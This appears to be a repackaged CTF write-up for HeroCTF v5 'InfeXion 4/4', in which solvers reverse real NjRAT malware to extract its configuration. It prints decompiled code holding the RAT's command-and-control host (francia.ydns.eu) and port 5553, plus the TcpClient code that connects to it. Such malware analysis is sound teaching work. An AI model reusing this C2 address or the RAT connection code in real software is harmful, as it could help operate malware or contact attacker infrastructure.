# InfeXion 4/4

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C6855400FD5061A`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Reverse/InfeXion_4/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Reverse/InfeXion_4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

The second binary seems to be the real malware! Extract its configuration. Warning : This series of challenges contains real world malware. Do not execute it on your host, use a VM !! The flag corresponds to the C2 protocol, host and port, e.g. <REDACTED_FLAG>. Format : <REDACTED_FLAG> Author : xanhacks

## Concept

The second binary seems to be the real malware! Extract its configuration. Warning : This series of challenges contains real world malware. Do not execute it on your host, use a VM !! The flag corresponds to the C2 protocol, host and port, e.g. <REDACTED_FLAG>. Format : <REDACTED_FLAG> Author : xanhacks

## Objective

Reproduce the documented solution for InfeXion 4/4 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up
- Write Up (command 2)

## Phases

### analysis: Write Up

This step is quite easy, NjRAT often stores its configuration in plaintext. You can extract this two variables which corresponds to the C2 and port. This two variables are used here to connect to its C2 using a TcpClient:

Documented artifact:
public static string H = "francia.ydns.eu";
public static string P = "5553";

### analysis: Write Up (command 2)

This step is quite easy, NjRAT often stores its configuration in plaintext. You can extract this two variables which corresponds to the C2 and port. This two variables are used here to connect to its C2 using a TcpClient:

Documented artifact:
OK.C = new TcpClient();
OK.C.ReceiveBufferSize = 204800;
OK.C.SendBufferSize = 204800;
OK.C.Client.SendTimeout = 10000;
OK.C.Client.ReceiveTimeout = 10000;
OK.C.Connect(OK.H, Conversions.ToInteger(OK.P));

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Reverse/InfeXion_4/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Reverse/InfeXion_4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
